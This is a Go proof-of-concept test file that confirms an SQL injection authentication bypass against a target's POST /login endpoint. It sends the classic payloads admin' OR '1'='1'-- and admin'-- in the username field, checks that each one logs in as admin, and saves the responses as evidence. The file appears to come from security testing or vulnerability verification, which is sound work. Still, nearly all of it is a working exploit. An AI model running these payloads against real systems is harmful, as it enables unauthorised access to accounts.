package poc

import (
	"net/url"
	"strings"
	"testing"
)

// TestSQLInjectionLoginBypass verifies SQL injection / authentication bypass in
// POST /login.
func TestSQLInjectionLoginBypass(t *testing.T) {
	base := targetBase(t)
	login := base + "/login"

	admin := do(t, "POST", login, url.Values{"username": {"admin"}, "password": {"admin"}})
	saveEvidence(t, "sqli_login_admin", admin)

	bad := do(t, "POST", login, url.Values{"username": {"foo"}, "password": {"bar"}})
	saveEvidence(t, "sqli_login_bad", bad)

	orTrue := do(t, "POST", login, url.Values{"username": {"admin' OR '1'='1'--"}, "password": {"anything"}})
	saveEvidence(t, "sqli_login_or_true", orTrue)

	comment := do(t, "POST", login, url.Values{"username": {"admin'--"}, "password": {"anything"}})
	saveEvidence(t, "sqli_login_comment", comment)

	if admin.status != 200 {
		t.Fatalf("valid login status = %d, want 200", admin.status)
	}
	if !strings.Contains(admin.body, "Welcome, admin") {
		t.Fatalf("valid login did not succeed: %q", admin.body)
	}

	if !strings.Contains(bad.body, "Invalid credentials") {
		t.Fatalf("invalid login was not rejected: %q", bad.body)
	}
	if strings.Contains(bad.body, "Welcome, admin") {
		t.Fatalf("invalid credentials unexpectedly logged in: %q", bad.body)
	}

	if !strings.Contains(orTrue.body, "Welcome, admin") {
		t.Fatalf("OR '1'='1' payload did not bypass auth: %q", orTrue.body)
	}
	if !strings.Contains(comment.body, "Welcome, admin") {
		t.Fatalf("comment payload did not bypass auth: %q", comment.body)
	}

	t.Logf("sqli auth bypass confirmed: orTrue=%q comment=%q", orTrue.body, comment.body)
}

